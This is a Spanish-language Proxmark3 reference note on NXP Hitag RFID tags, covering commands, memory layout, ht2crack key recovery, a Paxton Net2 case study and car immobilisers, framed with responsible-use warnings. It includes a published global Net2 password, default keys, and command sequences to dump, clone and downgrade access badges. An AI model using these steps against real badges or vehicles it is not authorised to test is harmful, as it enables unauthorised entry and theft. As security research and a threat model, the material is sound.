---
title: "Hitag Family - \x00PM3IC\x00"
aliases:
 - Hitag
 - Hitag2
 - HitagS
 - Hitag1
 - PCF7936
 - PCF7941
 - PCF7946
 - NXP Hitag
tags:
 - hitag
 - NXP
 - RFID
 - Proxmark3
date: 2026-06-08
---

# Hitag Family - Referencia Completa Proxmark3

> [!warning] Uso responsable
> Esta nota documenta investigación de seguridad, análisis técnico y modelos de amenaza sobre sistemas RFID/NFC/PACS. Úsala solo en laboratorio, hardware propio o entornos con autorización explícita. No debe aplicarse sobre sistemas ajenos, activos o en producción.

---

## Tabla de Contenidos

- [[#1. Visión General de la Familia Hitag]]
- [[#2. Comandos Proxmark3 para Hitag]]
- [[#3. Modos de Operación Hitag2]]
- [[#4. Estructura de Memoria Hitag2]]
- [[#5. Hitag2 Crypto - Ataques y Key Recovery]]
- [[#6. ht2crack5opencl - Crack OpenCL]]
- [[#7. Sniffing Hitag2]]
- [[#8. Paxton Net2 - Caso de Estudio]]
- [[#9. Inmobilizadores Automotrices]]
- [[#10. Análisis de clonabilidad / modelo de amenaza Hitag2]]
- [[#11. Hardware y Antenas]]
- [[#12. Hitag S]]
- [[#13. Hitag1 y Otras Variantes]]
- [[#14. Chips Emuladores y Magic Tags]]
- [[#15. Troubleshooting]]
- [[#16. Referencias y Recursos]]

---

## 1. Visión General de la Familia Hitag

La familia Hitag de NXP (anteriormente Philips) es una línea de transponders RFID de baja frecuencia (125 kHz) que incluye:

| Variante | Chip | Características |
|----------|------|-----------------|
| Hitag 1 | - | Legacy, soporte limitado en PM3 |
| Hitag 2 | PCF7935, PCF7936, PCF7941, PCF7946 | Modo password, crypto, publico. 48-bit key |
| Hitag S | Hitag S 2048 | Mismo cifrado que Hitag2 |
| Hitag u (micro) | HTMS1X01_8X01 | Emulacion FDX-B por defecto |
| Hitag Pro | PCF7939 | Poco investigado |
| Hitag 3 | PCF7938 | Poco soporte publico |

> [!info] Fabricante
> Todos los chips Hitag son fabricados por NXP Semiconductors. Los datasheets publicos son resumidos; los completos estan bajo NDA.

> [!tip] Datasheet Hitag Micro
> Disponible en: `https://www.nxp.com/docs/en/data-sheet/HTMS1X01_8X01.pdf`

---

## 2. Comandos Proxmark3 para Hitag

### 2.1 Comandos Principales `lf hitag`

| Comando | Descripcion |
|---------|-------------|
| `lf hitag info` | Muestra informacion del tag (UID, tipo, config byte) |
| `lf hitag list` | Lista historial de traza Hitag |
| `lf hitag reader` | Actua como lector Hitag |
| `lf hitag sim` | Simula transponder Hitag |
| `lf hitag sniff` | Captura comunicacion Hitag |
| `lf hitag writer` | Escribe en tag Hitag |
| `lf hitag dump` | Vuelca memoria completa del tag |
| `lf hitag wrbl` | Escribe un bloque individual |
| `lf hitag cc` | Testea todos los desafios (requiere archivo `challenges.cc`) |

### 2.2 Sub-comandos Reader

```
lf hitag reader <funcion#> [parametros]
```

| Funcion | Modo | Parametros | Descripcion |
|---------|------|------------|-------------|
| `01` | HitagS | `<nr> <ar>` | Leer todas las paginas, modo challenge |
| `02` | HitagS | `<key>` | Leer todas las paginas, modo crypto (key=0 sin auth) |
| `21` | Hitag2 | `<password>` | Leer todas las paginas, modo password. Default: `4D494B52` ("MIKR") |
| `22` | Hitag2 | `<nr> <ar>` | Leer todas las paginas, modo challenge |
| `23` | Hitag2 | `<key>` | Leer todas las paginas, modo crypto. Formato: ISK high + ISK low. Default: `4F4E4D494B52` ("ONMIKR") |
| `25` | Hitag2 | - | Testear autenticaciones grabadas |
| `26` | Hitag2 | - | Solo leer UID |

### 2.3 Ejemplos de Uso

```bash
# Leer UID unicamente
lf hitag reader --26

# Leer en modo password con clave conocida
lf hitag reader --21 -k BDF5E846

# Leer en modo crypto con clave de 6 bytes
lf hitag reader --23 -k 4F4E4D494B52

# Volcar memoria completa
lf hitag dump -k BDF5E846

# Escribir bloque individual
lf hitag wrbl --ht2 -k BDF5E846 -p 4 -d 01020304

# Sniffear comunicacion
lf hitag sniff
lf hitag list

# Leer tag HitagS en modo crypto
lf hitag reader --02 -k 4F4E4D494B52

# Escribir en tag HitagS
lf hitag writer --04 -k 4F4E4D494B52 -p 5 -d 01020304
```

### 2.4 Comando `lf cmdread` para Lectura Manual

```bash
# Enviar comando START_AUTH y capturar respuesta
lf cmdread d 80 z 100 o 200 c 11000

# Parametros mas especificos para Hitag2
lf cmdread d 50 z 116 o 166 e W3000 c W11000

# Parametros para lectura tipo osciloscopio
lf cmdread d 50 z 116 o 166 e W3000 s 3000 k c W11000
```

| Parametro | Descripcion |
|-----------|-------------|
| `d` | Delay del periodo OFF (decimal) |
| `z` | Periodo de tiempo ZERO (decimal) |
| `o` | Periodo de tiempo ONE (decimal) |
| `c` | Bytes de comando en unos y ceros |
| `e` | Codificacion de escritura |
| `s` | Numero de muestras a capturar |

> [!warning] Estado del codigo Hitag
> Los comandos `lf hitag *` necesitan refaccion. El codigo fue refactorizado en su momento y se volvio mas complejo, haciendo que funcionalidades como sniff y sim no funcionen correctamente. se ha indicado que deberia reescribirse desde cero.

---

## 3. Modos de Operación Hitag2

### 3.1 Config Byte (Pagina 3, primer byte)

El byte de configuracion en la pagina 3 determina el modo de operacion:

| Config Byte (hex) | Binario | Modo | Encoding |
|--------------------|---------|------|----------|
| `0x04` | `00000100` | Public mode A | Manchester |
| `0x06` | `00000110` | Password mode | Manchester |
| `0x0E` | `00001110` | Crypto mode | Manchester |
| `0xC8` | `11001000` | Crypto mode (locked) | Biphase |

### 3.2 Interpretacion del Config Byte

- **Bit 0-1:** Encoding (Manchester / Biphase)
- **Bit 2:** Crypto on/off
- **Bit 3:** Password mode on/off
- **Bits superiores:** Lock bits, permisos RW/RO de paginas

### 3.3 Flujo de Autenticacion por Modo

**Modo Password:**
```
Reader -> Tag: START_AUTH (11000)
Tag -> Reader: UID (32 bits)
Reader -> Tag: Password RWD (32 bits)
Tag -> Reader: Password TAG + Data pages
```

**Modo Crypto:**
```
Reader -> Tag: START_AUTH (11000)
Tag -> Reader: UID (32 bits)
Reader -> Tag: nR (nonce aleatorio, 32 bits)
Tag -> Reader: aR (respuesta autenticada, 32 bits) + data encriptado
```

> [!tip] Modo Hibrido
> En modo hibrido (public), las tags transmiten el contenido de las paginas de usuario (4-7) al ser activadas, sin necesidad de START_AUTH. Esto fue investigado por rtfcode para clonar badges sin autenticacion.

---

## 4. Estructura de Memoria Hitag2

### 4.1 Mapa de Memoria (8 paginas de 32 bits)

| Pagina | Contenido | Escribible |
|--------|-----------|------------|
| 0 | UID (solo lectura, fabrica) | No |
| 1 | Password / ISK high (primera mitad de clave crypto) | Depende de config |
| 2 | Password TAG / ISK low (segunda mitad de clave crypto) | Depende de config |
| 3 | Config byte (byte 0) + Tag Password (24 bits) | Depende de config |
| 4 | Data page 0 | Si (normalmente) |
| 5 | Data page 1 | Si (normalmente) |
| 6 | Data page 2 | Si (normalmente) |
| 7 | Data page 3 | Si (normalmente) |

### 4.2 Detalle Crypto Key

En modo crypto, la clave de 48 bits se almacena en:
- **Pagina 1:** 32 bits (high)
- **Pagina 2:** 16 bits (low, primeros 2 bytes)

El Tag Password (24 bits) esta en la pagina 3, bits 0-23.

### 4.3 Ejemplo de Dump Completo

```
[=] 00 | FD 21 47 13 | .!G. <- UID
[=] 01 | BD F5 E8 46 | ...F <- Password RWD (Paxton)
[=] 02 | 20 F0 4F 4E | .ON <- Password TAG
[=] 03 | 06 F9 07 C2 | .... <- Config (06=Password mode) + data
[=] 04 | 9F B3 C5 A9 | .... <- Data (numero de tarjeta codificado)
[=] 05 | AD BF 00 06 | .... <- Data (continuacion + tipo tag)
[=] 06 | 00 60 0F 8E | .`.. <- Data
[=] 07 | FF FF FF FF | .... <- Data
```

---

## 5. Hitag2 Crypto - Ataques y Key Recovery

### 5.1 Panorama de Ataques

| Ataque | Tipo | Requisitos | Implementacion |
|--------|------|------------|----------------|
| Crack 1 | Online (nonce replay) | RFIDler + tag fisico | RFIDler only |
| Crack 2 | Offline, time/memory tradeoff | 2+ pares nR/aR, UID | `ht2crack2` |
| Crack 3 | Offline | Muchos pares nR/aR, UID | `ht2crack3` |
| Crack 4 | Offline, naive brute force | 2 pares nR/aR, UID | `ht2crack4` |
| Crack 5 | Offline, SAT solver | 2 pares nR/aR, UID | `ht2crack5` / `ht2crack5opencl` |

> [!info] Charla de referencia
> Kev Sheldrake (rtfcode): "Cracking Hitag2 Crypto" - disponible en YouTube: `https://www.youtube.com/watch?v=abx1hQDCKyg`
> Paper original: "Gone in 360 Seconds - Hijacking with Hitag2"

### 5.2 Obtencion de nR/aR

Para crackear la clave crypto se necesitan **dos pares** de nR (nonce del reader) y aR (respuesta del tag):

1. **Sniffear** comunicacion entre reader y tag con `lf hitag sniff` o `lf sniff`
2. **Decodificar** manualmente la traza PWM
3. **Extraer** los 8 bytes (nR=4 bytes + aR=4 bytes) de cada autenticacion
4. **Alimentar** al crack5 con UID + 2 pares nR/aR

```bash
# Ejemplo de uso del crack5
./ht2crack5 <UID> <nR1> <aR1> <nR2> <aR2>

# Ejemplo con datos reales
./ht2crack5 737A4D6B 3070AB7D 3FCF9955 F1F1D013 28E6EB01
```

> [!warning] Sniffing poco fiable
> El sniffing de Hitag2 con Proxmark3 **no funciona bien** actualmente. Se recomienda usar RFIDler o construir una antena personalizada para capturar las trazas.

### 5.3 Validar nR/aR

Antes de ejecutar el crack, validar que los valores nR/aR son correctos:

```bash
# Intentar autenticar con un par nR/aR capturado
lf hitag reader --22 --nrar 0102030411223344
```

Si la autenticacion tiene exito, los valores son validos.

### 5.4 Modelo de amenaza: recuperacion de clave en inmovilizadores Hitag2

> [!warning] Uso responsable
> Solo sobre vehiculos/credenciales propios o con autorizacion; sobre vehiculos ajenos es delito.

El ataque de recuperacion de clave contra inmovilizadores basados en Hitag2 esta descrito en la literatura academica publicada: Garcia, Verdult et al., "Gone in 360 Seconds - Hijacking with Hitag2" (USENIX). El modelo de amenaza se apoya en que el cifrado LFSR de 48 bits de Hitag2 es debil: a partir de unas pocas autenticaciones capturadas (tuplas UID + pares nR/aR) es posible recuperar la clave crypto offline con las herramientas publicadas de la familia ht2crack (ver §5.1-5.3 y §6).

Esto demuestra por que Hitag2 ya no debe considerarse un transponder de inmovilizador seguro. La debilidad criptografica esta documentada; los detalles de captura de trazas y de criptoanalisis estan en las secciones anteriores como referencia tecnica. Esta entrada no proporciona una secuencia operativa de clonado/simulacion de llave funcional.

> [!info] Implicacion defensiva
> Los fabricantes han migrado a transponders con cifrado mas robusto (AES) precisamente por esta clase de debilidad. Sobre vehiculo propio, la defensa de capa adicional es la whitelist de UID en la ECU/IMMO (ver §9.3).

**Estado:** marco de criptoanalisis publicado; ver Apendice A y §16.4.

---

## 6. ht2crack5opencl - Crack OpenCL

### 6.1 Ubicacion

Herramienta en el directorio `/tools/hitag2crack/crack5opencl/` del repo \x00PM3IC\x00.

### 6.2 Sintaxis Completa

```bash
./ht2crack5opencl [options] {UID} {nR1} {aR1} {nR2} {aR2}
```

| Opcion | Descripcion | Default |
|--------|-------------|---------|
| `-p` | Seleccionar Platform(s) OpenCL. Multiples: `1,2,3` | all |
| `-d` | Seleccionar Device(s) OpenCL. Multiples: `1,2,3` | all |
| `-D` | Tipo de Device: `0`=GPU, `1`=CPU, `2`=all | GPU |
| `-S` | Tipo scheduler: `0`=secuencial, `1`=asincrono | 1 |
| `-P` | Profile (accel), de 0 a 10 | auto-tuning |
| `-F` | Forzar verificacion de clave con OpenCL | disabled |
| `-Q` | Motor de cola: `0`=forward, `1`=reverse, `2`=random | 0 |
| `-s` | Mostrar plataformas/devices y salir | - |
| `-V` | Mensajes de debug | - |
| `-v` | Version | - |
| `-h` | Ayuda | - |

### 6.3 Ejemplos de Uso

```bash
# Listar dispositivos disponibles
./ht2crack5opencl -s

# Ejecutar con todos los dispositivos GPU
./ht2crack5opencl 737A4D6B 3070AB7D 3FCF9955 F1F1D013 28E6EB01

# Seleccionar dispositivos especificos
./ht2crack5opencl -D 2 -Q 2 -p 1,2 -d 1,2,3 2ab12bf2 4B71E49D 6A606453 D79BD94B 16A2255B

# Ejecutar solo en CPU
./ht2crack5opencl ca448d30 C6F50C4E 5F1D1015 DD85A63F BBD454BD 4 cpu

# Forzar verificacion GPU
./ht2crack5opencl -F 1 -d 3 BF154A6D E72B5F16 93D589E0 C63806B7 42377FE8
```

### 6.4 Benchmarks Reportados

| Hardware | Tiempo (clave fuerte) | Profile/ACCEL |
|----------|----------------------|----------------|
| 4x RTX 3090 | ~7 segundos | auto |
| GTX 1080 Ti | ~75 segundos | 5 |
| RTX 2070 Super | ~118 segundos | 1 |
| GTX 960M (laptop) | ~415 segundos | 5 |
| Apple M1 GPU | ~2909 segundos | 0 |
| Jetson Nano (POCL) | ~12460 segundos (~3.5h) | auto |
| Intel i7-6700HQ CPU | ~306 segundos | 5 |
| Intel i5-8250U CPU | ~319 segundos | 3 |

> [!tip] ACCEL optimo
> El valor ACCEL optimo depende del hardware. Para GTX 1080 Ti, ACCEL=5 es ideal. Para Intel GPU, usar ACCEL=0 o 1. La version OpenCL detecta automaticamente el mejor perfil.

### 6.5 Workflow Recomendado

```bash
# 1. Listar dispositivos
./ht2crack5opencl -s

# 2. Tomar nota de platform id y device id

# 3. Ejecutar crack con dispositivos seleccionados
./ht2crack5opencl -d <device_id> <UID> <nR1> <aR1> <nR2> <aR2>
```

### 6.6 Dependencias

- OpenCL (NVIDIA CUDA, Intel CPU Runtime, o POCL para ARM)
- Make: `make clean && make`
- Para Mac: `make CC=clang LD=clang++ CLANGEVERYTHING=1`

> [!warning] Driver issues
> Drivers NVIDIA con kernel Linux >=5.9 pueden causar incompatibilidades. Solucion: actualizar drivers a version >=460 o usar kernel 5.8. Ver bug: `https://bugs.gentoo.org/753629`

### 6.7 Tests de Regresion

```bash
./pm3_tests.sh --long --gpu hitag2crack
```

---

## 7. Sniffing Hitag2

### 7.1 Metodos de Sniffing

| Metodo | Comando | Fiabilidad |
|--------|---------|------------|
| Hitag sniff dedicado | `lf hitag sniff` | Baja (PWM decoding problematico) |
| LF sniff generico | `lf sniff` + decodificacion manual | Media |
| RFIDler | Software dedicado | Alta |
| SDR / Osciloscopio | Captura cruda | Alta (requiere decodificacion) |

### 7.2 Configuracion de LF Sniff

```bash
# Configurar trigger level
lf config -t 20

# Iniciar sniff
lf sniff

# Ver datos capturados
data plot
```

> [!tip] Trigger levels
> Valores recomendados: `-t 20` o `-t 50`. Usar `data plot` para ver el spike deseado y ajustar.

### 7.3 Decodificacion Manual

En la comunidad se implemento un decodificador PWM personalizado (`lf hitag pwmdemod`) para decodificar las trazas capturadas con `lf sniff`. Esto fue necesario porque los decodificadores existentes no funcionaban para Hitag2.

**Protocolo fisico:**
- **Reader -> Tag:** PWM field modulation `11000` en Manchester, OOK 100% ASK, datos codificados por longitud de pulso binario
- **Tag -> Reader:** Carrier damping OOK ASK, Manchester encoding a 4 kHz

**Comandos basicos:**
- `11000` = START_AUTH
- `11111` + 32 bits UID = Respuesta del tag

### 7.4 RFIDler para Sniffing

El RFIDler tiene mejor soporte Hitag2 que el Proxmark3. El proceso es:

1. Configurar antena de ~374 uH
2. Sniffear comunicacion reader-tag
3. Extraer password (modo password) o nR/aR (modo crypto)

> [!info] Guia de sniffing con RFIDler
> `https://badcfe.org/how-to-sniff-with-an-rfidler`

---

## 8. Paxton Net2 - Caso de Estudio

### 8.1 Datos Generales

| Propiedad | Valor |
|-----------|-------|
| Sistema | Paxton Net2 |
| Tipo tag | Hitag2 (PCF7936) |
| Modo | Password |
| Password global | `BDF5E846` |
| Password transporte | `4D494B52` ("MIKR") |
| Paginas con datos | 4 y 5 (numero de tarjeta) |
| Paginas 6-7 | Data adicional / tipo de tag |

> [!warning] Paxton10 usa crypto mode
> Paxton10 utiliza Hitag2 en modo crypto y verifica tanto el UID como las paginas 4-7. No es posible la clonacion simple como en Net2.

### 8.2 Lectura de Tag Paxton Net2

```bash
# Leer con password conocido
lf hitag reader --21 -k BDF5E846

# Volcar memoria completa
lf hitag dump -k BDF5E846
```

### 8.3 Decodificacion del Numero de Tarjeta

El numero de tarjeta Paxton Net2 (8 digitos) se codifica en las paginas 4 y 5 usando BCD de 5 bits con paridad impar:

```
Page 4: 9F B3 C5 A9 -> 10011 11011 00110 00101 10101 00101 001
Page 5: AD BF 00 06 -> 10101 11101 11111 00000 00000 00000 110
```

Cada grupo de 5 bits: primer bit = paridad impar, bits 2-5 = digito BCD.

Ejemplo decodificacion:
```
10011 -> parity=1 (odd), data=0011 = 3
11011 -> parity=1 (odd), data=1011 = B (stop char)
00110 -> parity=0 (even), data=0110 = 6
...
```

> [!tip] Calculadora online
> Conversor Paxton Hitag2 a EM4100: `https://static.badcfe.org/paxton-covert`
> Codigo fuente: `https://gist.github.com/natmchugh/e8f08350a606dc68bbffbc0f6c44017b`

### 8.4 Downgrade Attack (Paxton Net2 -> EM4100)

> [!warning] Por que es una debilidad (no receta)
> Solo sobre credenciales propias o con autorizacion. Este apartado documenta *por que* el modo password de Paxton Net2 es una debilidad de diseno: el numero de tarjeta viaja en paginas legibles con un password global publico (`BDF5E846`), sin secreto por-tarjeta, y los lectores multi-formato post-2015 aceptan ademas EM4100 (sin ningun cifrado). La implicacion defensiva es que un sistema Net2 en modo password no ofrece resistencia a copia: la mitigacion es migrar a Paxton10/crypto mode (verifica UID + paginas 4-7) y deshabilitar la aceptacion de formatos legacy EM4100 en los lectores.

Los lectores Paxton multi-formato (post-2015) pueden leer tarjetas EM4100. La conversion del numero de tarjeta Hitag2 a formato EM4100 ilustra esta debilidad de downgrade:

```bash
# 1. Leer tag Paxton
lf hitag reader --21 -k BDF5E846

# 2. Convertir paginas 4-5 a ID EM4100 (usar calculadora)

# 3. Clonar a T5577
lf em 410x clone --id <hex-convertido>
```

### 8.5 Clonacion Hitag2 a Hitag2

```bash
# Escribir cada pagina individualmente al tag destino
lf hitag wrbl --ht2 -k BDF5E846 -p 4 -d <page4_data>
lf hitag wrbl --ht2 -k BDF5E846 -p 5 -d <page5_data>
lf hitag wrbl --ht2 -k BDF5E846 -p 6 -d <page6_data>
lf hitag wrbl --ht2 -k BDF5E846 -p 7 -d <page7_data>
```

> [!warning] No tocar paginas 0-3
> NUNCA escribir en las paginas 0-3 de un tag Hitag2 sin saber exactamente lo que se hace. Escribir la password incorrecta puede brickear el tag permanentemente. Si se corrompe el password, probar `FFFFFFFF` ya que es el valor mas comun de escritura fallida.

### 8.6 Switch2

El sistema Switch2 de Paxton codifica mas datos en las paginas 4-7 que Net2. El numero de tarjeta se codifica de manera diferente y hay datos adicionales que determinan si la tarjeta se enrola por numero Net2 o por un numero convolucionado.

### 8.7 Vulnerabilidad RCE

En 2023 se publico una vulnerabilidad RCE en Paxton Net2:
`https://labs.withsecure.com/advisories/paxton-net2-rce`

Permite obtener la connection string de la base de datos y agregar usuarios directamente.

---

## 9. Inmobilizadores Automotrices

### 9.1 Chips Automotrices Hitag2

| Chip | Uso | Notas |
|------|-----|-------|
| PCF7935 | Inmobilizadores basicos | Hitag2 |
| PCF7936 (ID46) | Inmobilizadores | Hitag2, mas comun |
| PCF7941 | Llaves con remote | Hitag2 + UHF remote |
| PCF7946 (Hitag2+) | Llaves con remote mejoradas | Hitag2+ con bit BSEL |
| PCF7952 | Llaves Hyundai | Hitag, poco investigado |
| NXP 26A0700 / 7961 | Emulador | Emula 7936 |

### 9.2 Estructura de Inmobilizador

El sistema de inmobilizador tipico tiene:
1. **Llave/Tag** con transponder Hitag2
2. **ISM** (Ignition Switch Module) con antena LF 125 kHz
3. **CIM/IMMO** (Column Integration Module) con EEPROM con whitelist de UIDs
4. **ECU/EMU** con Vehicle ID (mastercode)

### 9.3 Modelo de amenaza: inmovilizadores con PCF7941

> [!warning] Uso responsable
> Solo sobre vehiculos/credenciales propios o con autorizacion; sobre vehiculos ajenos es delito.

Las llaves de inmovilizador con chip PCF7941 (Hitag2 + remote UHF) son vulnerables a la misma clase de recuperacion de clave que el resto de la familia Hitag2, por la debilidad del cifrado LFSR de 48 bits descrita en el criptoanalisis publicado (Garcia, Verdult et al., "Gone in 360 Seconds"; herramientas ht2crack, ver §5 y §6). El algoritmo de ataque es el mismo: a partir de tuplas UID + nR/aR capturadas se recupera la clave crypto offline.

Esta entrada documenta la debilidad como referencia tecnica; no incluye la secuencia operativa de captura ni el paso de simulacion de una llave funcional.

> [!warning] Whitelist de UID
> Los vehiculos whitelistean los UIDs de las llaves. Incluso crakeando la clave crypto, la ECU puede rechazar una llave clonada si su UID no esta en la lista. Se necesitan "magic tags" con UID programable para clonacion completa.

### 9.4 Passwords Automotrices Conocidos

Las passwords de los transponders automotrices en modo crypto son generalmente diferentes para cada vehiculo. Herramientas comerciales como Xhorse Key Tool pueden calcular estas passwords a partir del UID del chip.

> [!info] Chips Super Xhorse
> Los chips XT27A01 / XT27A66 (Xhorse Super Chip) pueden emular Hitag2 en modo password y crypto, incluyendo la modificacion del bloque 0 (UID). Se programan como PCF7936.

### 9.5 Direct Serial Access

Los chips PCF79xx pueden ser leidos conectando 4 pines directamente a un lector apropiado, sin necesidad de RF. Sin embargo, el baud rate via serial sigue siendo insuficiente para brute force de la clave de 48 bits.

---

## 10. Análisis de clonabilidad / modelo de amenaza Hitag2

> [!warning] Uso responsable
> Solo sobre credenciales propias o con autorizacion. Esta seccion evalua la *resistencia a copia* de cada sistema (por que unos modos son debiles y otros no). La conclusion practica es defensiva: el modo password y el downgrade EM4100 carecen de resistencia a clonado, mientras que el modo crypto con verificacion de UID + magic tag programable (no disponible publicamente) es la barrera real.

### 10.1 Viabilidad

| Sistema | Clonable? | Metodo |
|---------|-----------|--------|
| Paxton Net2 (password mode) | Si | Copiar paginas 4-7 a tag Hitag2 en blanco |
| Paxton Net2 (downgrade) | Si | Convertir a EM4100 y escribir en T5577 |
| Paxton10 (crypto) | Parcial | Necesita magic tag con UID programable |
| Inmobilizadores (crypto) | Dificil | Necesita clave crackeada + magic tag |
| Modo publico | Si | Directo |

### 10.2 Limitaciones

1. **UID no modificable** en tags Hitag2 genuinos (NXP). La pagina 0 es read-only de fabrica.
2. **No existen** "magic Hitag2" tags publicamente disponibles (en la comunidad se ha estimado un coste de tooling de ~10K GBP; estimacion pendiente de validar).
3. **Xhorse Super Chips** (XT27A01/XT27A66) son la unica opcion conocida para emular Hitag2 con UID modificable.
4. **Escritura poco fiable** con Proxmark3 - problemas de acoplamiento y timings.

### 10.3 Procedimiento de Escritura

```bash
# 1. Leer tag original
lf hitag dump -k <password_or_key>

# 2. Escribir paginas 4-7 al tag destino (una por una)
lf hitag wrbl --ht2 -k <password> -p 4 -d <data_page4>
lf hitag wrbl --ht2 -k <password> -p 5 -d <data_page5>
lf hitag wrbl --ht2 -k <password> -p 6 -d <data_page6>
lf hitag wrbl --ht2 -k <password> -p 7 -d <data_page7>

# 3. Verificar
lf hitag reader --21 -k <password>
```

### 10.4 Preparar Xhorse Super Chip

1. Usar Xhorse Mini Key Tool para configurar el chip como ID46 (PCF7936)
2. Leer con PM3: `lf hitag reader --21 -k 4D494B52` (password de transporte)
3. Escribir datos de las paginas 4-7
4. Cambiar password si es necesario
5. Cambiar config byte si es necesario

---

## 11. Hardware y Antenas

### 11.1 Antenas Recomendadas

| Antena | Uso | Notas |
|--------|-----|-------|
| RDV4 standard | Tags normales | Posicionar en el lateral, perpendicular |
| RDV4 flipped out (LF exposed) | Hitag2 | Excelente acoplamiento directo |
| Ferrite antenna | Tags pequenos | Lateral a lo largo del eje radial |
| Antena casera (~374 uH) | RFIDler | Sintonizada para RFIDler |
| Antena casera (diametro barril auto) | Inmobilizadores | ~40-50 espiras, alambre 0.2mm, nucleo ferrita 10mm |
| Dangerous Things xSeries LF | Tags de llave | Buena coupling con chip extraido |

### 11.2 Posicionamiento

- **Tags normales:** Entre los 2 tornillos de la antena LF standard, perpendicularmente
- **Car keys:** Posicionar la antena entre el llavero y el barril del inmobilizador, verticalmente para sniffing, horizontalmente para lectura/escritura
- **RDV4.01 con LF antenna flipped out:** Contacto directo con el tag funciona muy bien para Hitag2

### 11.3 Sintonizacion

```bash
# Verificar sintonia de antena
hw tune

# Ver señal en modo osciloscopio
data plot
lf read s 3000 @
```

### 11.4 Antena para Inmobilizadores (construccion de comunidad)

Especificaciones documentadas en comunidad:
- Alambre 0.2mm
- Nucleo de ferrita ~10mm
- ~40-50 espiras
- Diametro similar al barril de la llave
- Vertical para sniffing, horizontal para R/W

> [!tip] Antena RFIDler
> Las antenas de RFIDler estan sintonizadas a ~374 uH. El RFIDler fue disenado por Adam Laurie (Major Malfunction) con antenas especificas para llaves de auto que funcionan correctamente.

---

## 12. Hitag S

### 12.1 Caracteristicas

- Usa el **mismo cifrado** que Hitag2
- Tags como Saflok InSync (Kaba) usan Hitag S 2048
- El diseno de la llave (formato stick insertable) hace muy dificil sniffear la comunicacion

### 12.2 Comandos

```bash
# Leer HitagS en modo crypto
lf hitag reader --02 -k <key>

# Leer HitagS en modo challenge
lf hitag reader --01 <nr> <ar>
```

### 12.3 Limitaciones

> [!warning] Hitag S y Saflok InSync
> Las llaves Saflok InSync usan Hitag S. No se puede sniffear facilmente debido al diseno del reader (insertable). No hay tags magic Hitag S disponibles. En la comunidad se ha indicado que actualmente no hay nada que se pueda hacer con estas.
>
> **Estado:** observado en comunidad; pendiente de validar.

### 12.4 Hitag S en Modo Plain

Para interactuar con Hitag S en modo plain usando `lf cmdread`:

```bash
# UID request
lf cmdread -d 50 -z 116 -o 166 -e W3000 -s 3000 -k -c W11000

# Select
lf cmdread -d 50 -z 116 -o 166 -e W3000 -s 3000 -k --crc-ht -c W0000010010101111100110001110000101101

# Writeblock
lf cmdread -d 50 -z 116 -o 166 -e W3000 --crc-ht -c W100000000100 -s 5000
```

---

## 13. Hitag1 y Otras Variantes

### 13.1 Hitag1

- **Soporte en PM3:** No implementado
- "We lack support, but try HTS" (HitagS commands)
- Para detectar Hitag1: intentar `lf hitag reader --02` con key aleatorio y `lf hitag reader --26`

### 13.2 Hitag Micro (u)

- Datasheet: `https://www.nxp.com/docs/en/data-sheet/HTMS1X01_8X01.pdf`
- Viene en modo emulacion FDX-B por defecto
- Requiere comandos PM3 adicionales para interactuar

### 13.3 Hitag3 / Hitag Pro

- **PCF7938** (Hitag 3) / **PCF7939** (Hitag Pro)
- Poca informacion publica disponible
- No hay soporte en Proxmark3

---

## 14. Chips Emuladores y Magic Tags

### 14.1 Xhorse Super Chip

| Modelo | Capacidades |
|--------|-------------|
| XT27A01 | Emula varios transponders incluyendo Hitag2 |
| XT27A66 | Similar al XT27A01 |

- Se configuran con **Xhorse Mini Key Tool** como ID46 (PCF7936)
- Permite modificar el **UID** (bloque 0)
- Funciona en modo password y crypto
- Costo: ~2.50 GBP por unidad (segun Nat@badcfe)
- **Proxmark3 puede leer y escribir** en estos chips

### 14.2 NXP 26A0700 / 7961

- Chip emulador NXP que corre como PCF7936
- El ID bit en el UID coincide con PCF7946
- Solo se puede agregar al whitelist del IMMO programando el EEPROM del IMMO

### 14.3 Limitaciones de Flipper Zero

- El Flipper Zero **no soporta Hitag2** para nada mas que lectura de UID
- **Razon:** El sistema LFRFID del Flipper no soporta comunicacion challenge-response bidireccional, solo comunicacion unidireccional. Esto fue un sacrificio para soportar tarjetas Indala (que trabajan a 62.5 kHz)
- RogueMaster firmware agrego soporte basico Hitag1 (lectura UID + emulacion)

---

## 15. Troubleshooting

### 15.1 Problemas Comunes y Soluciones

| Problema | Causa | Solucion |
|----------|-------|----------|
| `lf hitag reader 26` no lee | Tag en emulacion (responde antes del comando) | Usar `lf cmdread` con delay mayor |
| `Authentication failed!` intermittente | Acoplamiento deficiente | Ajustar posicion del tag, usar antena ferrita |
| `UID Request failed!` | Tag no responde, modo incorrecto, o codificacion biphase | Probar diferentes modos (01, 02, 21, 22, 23, 26) |
| Escritura escribe `FFFFFFFF` | Problema de timing en la escritura | Usar branch con fix de timing (PR #1983), o usar RDV4 con antenna flipped out |
| `Password failed!` despues de escribir password | Escritura corrupta del password | Probar `FFFFFFFF`, `BDF5E846`, o datos parciales |
| Hitag2 no detectado con `lf search` | Tag en modo crypto, antena insuficiente | Usar `lf hitag reader --26` o `lf cmdread` |
| `ht2crack5opencl` no ve GPU NVIDIA | Drivers OpenCL rotos / kernel incompatible | Actualizar drivers NVIDIA a >=460, verificar `/etc/OpenCL/vendors/` |
| `This command is not available in this mode` | Build de 256KB sin soporte Hitag | Recompilar con Hitag habilitado |
| Tag brickeado despues de escribir config | Config byte incorrecto (ej. modo public B + crypto) | Intentar leer en el nuevo modo, o usar Xhorse tool para resetear |
| clBuildProgram failed en Mac | Apple convierte OpenCL a Metal, `lop3.b32` no soportado | Compilar sin instrucciones `lop3.b32` (ya fixed en repo) |
| No devices found en OpenCL | Instalacion de Intel OpenCL rompio NVIDIA | Verificar `/etc/OpenCL/vendors/nvidia.icd`, reinstalar drivers NVIDIA |
| Error `corrupted double-linked list` | Buffer freelist demasiado pequeno para multi-device | Fixed en commits posteriores |
| `Error: the selected profile is not allowed (255)` | Auto-deteccion de perfil fallida | Especificar profile manualmente: `./ht2crack5opencl ... 0` |

### 15.2 Lectura Fallida - Diagnostico Paso a Paso

```bash
# 1. Verificar si el tag responde a algo
lf search

# 2. Intentar leer UID
lf hitag reader --26

# 3. Ver info del tag
lf hitag info

# 4. Probar password por defecto
lf hitag reader --21 -k 4D494B52

# 5. Probar password conocido del sistema
lf hitag reader --21 -k BDF5E846

# 6. Probar modo crypto con clave default
lf hitag reader --23 -k 4F4E4D494B52

# 7. Probar modo challenge
lf hitag reader --22 --nrar 0102030411223344

# 8. Si nada funciona, sniffear con reader legitimo
lf config -t 20
lf sniff
data plot

# 9. Intentar lectura manual tipo osciloscopio
